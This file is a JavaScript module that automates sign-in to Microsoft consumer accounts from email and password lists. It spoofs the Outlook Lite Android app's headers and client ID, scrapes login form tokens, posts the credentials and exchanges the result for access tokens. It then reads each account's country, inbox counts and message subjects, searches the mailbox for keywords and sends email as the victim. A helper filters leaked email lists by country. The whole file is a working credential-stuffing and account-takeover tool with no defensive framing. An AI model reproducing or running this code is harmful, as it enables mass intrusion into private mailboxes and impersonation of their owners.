import fs from "fs";
import readline from "readline";

const formatData = () => {

    const inputFilePath = `./../original_data.txt`;
    const outputFilePath = `./../new_data.txt`;

    const readStream = fs.createReadStream(inputFilePath);

    const writeStream = fs.createWriteStream(outputFilePath);

    const rl = readline.createInterface({
        input: readStream,
        crlfDelay: Infinity,
    });

    const data = [];

    rl.on('line', (line) => {
        const dataLine = line.split(" | ");
        const obj = {
            email: dataLine[0],
            country: dataLine[1].split(" = ")[1],
            occ: +dataLine[dataLine.length - 1]?.split(" - ")[1],
        };
        if(obj.occ >= 3 && ["US", "UK", "CA"].includes(obj.country)) {
            data.push(obj);
        }
    });

    rl.on('close', () => {
        data.sort((a, b) => {
            return b.occ - a.occ
        });
        data.forEach( (el) => {
            writeStream.write(`${el.email} - ${el.country} - ${el.occ}\n`);
        });
    });
}

const getIdp = async (client, user, coid) => {

    try {
        const idpRes = await client.get(`https://odc.officeapps.live.com/odc/emailhrd/getidp?hm=1&emailAddress=${user}`, {
            headers: {
              'X-OneAuth-AppName': 'Outlook Lite',
              'X-Office-Version': '3.11.0-minApi24',
              'X-CorrelationId': coid,
              'X-Office-Application': '145',
              'X-OneAuth-Version': '1.83.0',
              'X-Office-Platform': 'Android',
              'X-Office-Platform-Version': '28',
              'Enlightened-Hrd-Client': '0',
              'X-OneAuth-AppId': 'com.microsoft.outlooklite',
              'User-Agent': 'Dalvik/2.1.0 (Linux; U; Android 9; SM-G975N Build/PQ3B.190801.08041932)',
              'Host': 'odc.officeapps.live.com',
              'Connection': 'Keep-Alive',
              'Accept-Encoding': 'gzip'
            }
        });
    
        return idpRes.data;
    } catch (error) {
        console.log("Failed to get IDP : ", error);
        //throw new Error("Failed to get IDP");
    }
}

const goAuth = async (client, user, coid) => {

    try {
        const authUrl = `https://login.microsoftonline.com/consumers/oauth2/v2.0/authorize?client_info=1&haschrome=1&login_hint=${user}&mkt=en&response_type=code&client_id=e9b154d0-7658-433b-bb25-6b8e0a8a7c59&scope=profile%20openid%20offline_access%20https%3A%2F%2Foutlook.office.com%2FM365.Access&redirect_uri=msauth%3A%2F%2Fcom.microsoft.outlooklite%2Ffcg80qvoM1YMKJZibjBwQcDfOno%253D`;
    
        const oauthRes = await client.get(authUrl, {
            headers: {
                'Host': 'login.microsoftonline.com',
                'Connection': 'keep-alive',
                'Upgrade-Insecure-Requests': '1',
                'User-Agent': 'Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                'return-client-request-id': 'false',
                'client-request-id': '205740b4-7709-4500-a45b-b8e12f66c738',
                'x-ms-sso-ignore-sso': '1',
                'correlation-id': coid,
                'x-client-ver': '1.1.0+9e54a0d1',
                'x-client-os': '28',
                'x-client-sku': 'MSAL.xplat.android',
                'x-client-src-sku': 'MSAL.xplat.android',
                'X-Requested-With': 'com.microsoft.outlooklite',
                'Sec-Fetch-Site': 'none',
                'Sec-Fetch-Mode': 'navigate',
                'Sec-Fetch-User': '?1',
                'Sec-Fetch-Dest': 'document',
                'Accept-Encoding': 'gzip, deflate',
                'Accept-Language': 'en-US,en;q=0.9'
            }
        });
    
        const postUrlMatch = oauthRes.data.match(/urlPost":"([^"]+)"/);
        const url = postUrlMatch ? postUrlMatch[1] : null;
    
        const ppftMatch = oauthRes.data.match(/name=\\\"PPFT\\\" id=\\\"i0327\\\" value=\\\"([^\\"]+)\\\"/);
        const ppft = ppftMatch ? ppftMatch[1] : null;
    
        const ad = authUrl.split('haschrome=1')[0];
        
        console.log(`URL : ${url}`);
        console.log(`PPFT : ${ppft}`);
        console.log(`AD : ${ad}`);
        
        return { url, ppft, ad};
    } catch(error) {
        console.log("Failed to Auth : ", error);
        //throw new Error("Failed to Auth", error);
    }
}

const gatherAllCookies = (jar) => {
    const liveCookies = jar.getCookiesSync('https://login.live.com');
    const officeCookies = jar.getCookiesSync('https://login.microsoftonline.com');
    const allCookies = [...liveCookies, ...officeCookies];
    return allCookies;
}

const getCookieValue = (allCookies, name) => {
    const cookie = allCookies.find(c => c.key === name);
    return cookie ? cookie.value : '';
};

const login = async (jar, client, user, pass, coid, url, ppft, ad) => {

    try {
        const LOGIN = `i13=1&login=${user}&loginfmt=${user}&type=11&LoginOptions=1&lrt=&lrtPartition=&hisRegion=&hisScaleUnit=&passwd=${pass}&ps=2&psRNGCDefaultType=&psRNGCEntropy=&psRNGCSLK=&canary=&ctx=&hpgrequestid=&PPFT=${ppft}&PPSX=PassportR&NewUser=1&FoundMSAs=&fspost=0&i21=0&CookieDisclosure=0&IsFidoSupported=0&isSignupPost=0&isRecoveryAttemptPost=0&i19=9960`;
    
        const CONTENT_LENGTH = Buffer.byteLength(LOGIN, 'utf-8');

        const allCookies = gatherAllCookies(jar);
    
        const loginPostRes = await client.post(url, LOGIN, {
            headers: {
                'Host': 'login.live.com',
                'Connection': 'keep-alive',
                'Content-Length': CONTENT_LENGTH.toString(),
                'Cache-Control': 'max-age=0',
                'Upgrade-Insecure-Requests': '1',
                'Origin': 'https://login.live.com',
                'Content-Type': 'application/x-www-form-urlencoded',
                'User-Agent': 'Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36 PKeyAuth/1.0',
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                'X-Requested-With': 'com.microsoft.outlooklite',
                'Sec-Fetch-Site': 'same-origin',
                'Sec-Fetch-Mode': 'navigate',
                'Sec-Fetch-User': '?1',
                'Sec-Fetch-Dest': 'document',
                'Referer': `${ad}haschrome=1`,
                'Accept-Encoding': 'gzip, deflate',
                'Accept-Language': 'en-US,en;q=0.9',
                'Cookie': `MSPRequ=${getCookieValue(allCookies, 'MSPRequ')}; uaid=${getCookieValue(allCookies, 'uaid')}; RefreshTokenSso=${getCookieValue(allCookies, 'RefreshTokenSso')}; MSPOK=${getCookieValue(allCookies, 'MSPOK')}; OParams=${getCookieValue(allCookies, 'OParams')}; MicrosoftApplicationsTelemetryDeviceId=${coid}`
            },
            maxRedirects: 0,
            validateStatus: status => status < 400 || status === 302
        });

        const cookies = loginPostRes.headers['set-cookie'] || [];
        const location = loginPostRes.headers.location || '';
        const codeMatch = location.match(/code=([^&]+)/);
        const code = codeMatch ? codeMatch[1] : null;
        const clientInfoMatch = location.match(/client_info=([^&]+)/);
        const clientInfo = clientInfoMatch ? clientInfoMatch[1] : null;
        
        return { cookies, code, clientInfo};
    } catch(error) {
        console.log("Failed to login : ", error);
        // throw new Error("Failed to login", error);
    }
}

const getToken = async (client, cookies, code) => {

    try {
        const mspcidCookie = cookies.find(c => c.startsWith('MSPCID='));
        const MSPCID = mspcidCookie ? mspcidCookie.split(';')[0].split('=')[1] : null;
    
        const cid = MSPCID ? MSPCID.toUpperCase() : null;
    
        const tokenRes = await client.post('https://login.microsoftonline.com/consumers/oauth2/v2.0/token',
        new URLSearchParams({
            client_info: '1',
            client_id: 'e9b154d0-7658-433b-bb25-6b8e0a8a7c59',
            redirect_uri: 'msauth://com.microsoft.outlooklite/fcg80qvoM1YMKJZibjBwQcDfOno%3D',
            grant_type: 'authorization_code',
            code: code,
            scope: 'profile,openid,offline_access,https://outlook.office.com/M365.Access'
        }).toString(),
        {
            headers: {
            'Content-Type': 'application/x-www-form-urlencoded'
            },
            maxRedirects: 0,
            validateStatus: status => status < 400 || status === 302
        });
        
        if (!tokenRes.data || !tokenRes.data.access_token) {
            throw new Error('Token exchange failed: no access_token found');
        }
    
        const atk = tokenRes.data.access_token;
    
        return {
            cid,
            atk
        };
    } catch(error) {
        console.log("Failed to get Token : ", error);
        //throw new Error("Failed to get Token", error);
    }
}

const getCountry = async (client, atk, cid) => {
    try {
        const response = await client.get('https://substrate.office.com/profileb2/v2.0/me/V1Profile', {
            headers: {
              'User-Agent': 'Outlook-Android/2.0',
              'Pragma': 'no-cache',
              'Accept': 'application/json',
              'ForceSync': 'false',
              'Authorization': `Bearer ${atk}`,
              'X-AnchorMailbox': `CID:${cid}`,
              'Host': 'substrate.office.com',
              'Connection': 'Keep-Alive',
              'Accept-Encoding': 'gzip'
            }
        });
    
        return response.data.accounts[0].location;
    } catch(error) {
        console.log("Failed to get Country : ", error);
        //throw new Error("Failed to get Country", error);
    }
}

const getStats = async (client, user, coid, atk) => {

    try {
        const startupDataRes = await client.post(
            `https://outlook.live.com/owa/${encodeURIComponent(user)}/startupdata.ashx?app=Mini&n=0`,
            '',
            {
                headers: {
                    'Content-Type': 'application/json',
                    'Host': 'outlook.live.com',
                    'content-length': '0',
                    'x-owa-sessionid': coid,
                    'x-req-source': 'Mini',
                    'authorization': `Bearer ${atk}`,
                    'user-agent': 'Mozilla/5.0 (Linux; Android 9; SM-G975N Build/PQ3B.190801.08041932; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/91.0.4472.114 Mobile Safari/537.36',
                    'action': 'StartupData',
                    'x-owa-correlationid': coid,
                    'ms-cv': 'YizxQK73vePSyVZZXVeNr+.3',
                    'content-type': 'application/json; charset=utf-8',
                    'accept': '*/*',
                    'origin': 'https://outlook.live.com',
                    'x-requested-with': 'com.microsoft.outlooklite',
                    'sec-fetch-site': 'same-origin',
                    'sec-fetch-mode': 'cors',
                    'sec-fetch-dest': 'empty',
                    'referer': 'https://outlook.live.com/',
                    'accept-encoding': 'gzip, deflate',
                    'accept-language': 'en-US,en;q=0.9'
                }
            }
        );
    
        const data = JSON.stringify(startupDataRes.data);
    
        const totalInboxMatch = data.match(/DisplayName":"Inbox","TotalCount":(\d+)/);
        const unreadMatch = data.match(/"UnreadCount":(\d+)/);
        const subjectMatch = data.match(/"ConversationTopic":"(.*?)",/);
    
        const totalInbox = totalInboxMatch ? parseInt(totalInboxMatch[1], 10) : null;
        const totalUnread = unreadMatch ? parseInt(unreadMatch[1], 10) : null;
        const inboxSubject = subjectMatch ? subjectMatch[1] : null;
    
        return {
            totalInbox,
            totalUnread,
            inboxSubject
        };
    } catch(error) {
        console.log("Failed to get stats : ", error);
        //throw new Error("Failed to get stats", error);
    }
}

const search = async (client, k, atk, cid) => {

    const body = `{
        "Cvid": "7ef2720e-6e59-ee2b-a217-3a4f427ab0f7",
        "Scenario": { "Name": "owa.react" },
        "TimeZone": "Egypt Standard Time",
        "TextDecorations": "Off",
        "EntityRequests": [{
          "EntityType": "Conversation",
          "ContentSources": ["Exchange"],
          "Filter": {
            "Or": [
              { "Term": { "DistinguishedFolderName": "msgfolderroot" } },
              { "Term": { "DistinguishedFolderName": "DeletedItems" } }
            ]
          },
          "From": 0,
          "Query": { "QueryString": "${k}" },
          "RefiningQueries": null,
          "Size": 25,
          "Sort": [
            { "Field": "Score", "SortDirection": "Desc", "Count": 3 },
            { "Field": "Time", "SortDirection": "Desc" }
          ],
          "EnableTopResults": true,
          "TopResultsCount": 3
        }],
        "AnswerEntityRequests": [{
          "Query": { "QueryString": "${k}" },
          "EntityTypes": ["Event", "File"],
          "From": 0,
          "Size": 10,
          "EnableAsyncResolution": true
        }],
        "QueryAlterationOptions": {
          "EnableSuggestion": true,
          "EnableAlteration": true,
          "SupportedRecourseDisplayTypes": [
            "Suggestion",
            "NoResultModification",
            "NoResultFolderRefinerModification",
            "NoRequeryModification",
            "Modification"
          ]
        },
        "LogicalId": "446c567a-02d9-b739-b9ca-616e0d45905c"
    }`;

    try {
        const searchResponse = await client.post(
          'https://outlook.live.com/search/api/v2/query?n=124&cv=tNZ1DVP5NhDwG%2FDUCelaIu.124',
          body,
          {
            headers: {
              'User-Agent': 'Outlook-Android/2.0',
              'Pragma': 'no-cache',
              'Accept': 'application/json',
              'ForceSync': 'false',
              'Authorization': `Bearer ${atk}`,
              'X-AnchorMailbox': `CID:${cid}`,
              'Host': 'substrate.office.com',
              'Connection': 'Keep-Alive',
              'Accept-Encoding': 'gzip',
              'Content-Type': 'application/json'
            }
          }
        );
    
        return searchResponse.data.EntitySets[0].ResultSets;
    } catch(error) {
        console.log("Failed to search : ", error);
        //throw new Error("Failed to search", error);
    }

}

const sendEmail = async(client, email, atk, coid) => {

    // const body = `
    // {
    //     "__type": "SendItemJsonRequest:#Exchange",
    //     "Header": {
    //     "RequestServerVersion": "Exchange2015"
    //     },
    //     "Body": {
    //     "ItemIds": [],
    //     "SaveItemToFolder": true,
    //     "ReferenceItemId": null,
    //     "MessageDisposition": "SendAndSaveCopy",
    //     "Items": [
    //         {
    //         "__type": "Message:#Exchange",
    //         "Subject": "Test Email",
    //         "Body": {
    //             "BodyType": "Text",
    //             "Value": "hello"
    //         },
    //         "ToRecipients": [
    //             {
    //             "EmailAddress": {
    //                 "Address": "${email}"
    //             }
    //             }
    //         ]
    //         }
    //     ]
    //     }
    // }
    // `;

    const body = `
    {
        "message": {
            "subject": "Meet for lunch?",
            "body": {
            "contentType": "Text",
            "content": "The new cafeteria is open."
            },
            "toRecipients": [
            {
                "emailAddress": {
                "address": ${email}
                }
            }
            ],
            "ccRecipients": [
            {
                "emailAddress": {
                "address": ${email}
                }
            }
            ]
        },
        "saveToSentItems": "false"
    }
    `;

    try {
        const sendingEmailResponse = await client.post(
          'https://graph.microsoft.com/v1.0/me/sendMail',
          body,
          {
            headers: {
              'Content-Type': 'application/json',
              'Authorization': `Bearer ${atk}`
            },
            maxRedirects: 0
          }
        );

        console.log(sendingEmailResponse);
        return;
    } catch(error) {
        console.log("Failed to send email : ", error.response.data);
        //throw new Error("Failed to search", error);
    }
}

export { 
    formatData,
    getIdp,
    goAuth,
    login,
    getToken,
    getCountry,
    getStats,
    search,
    sendEmail
};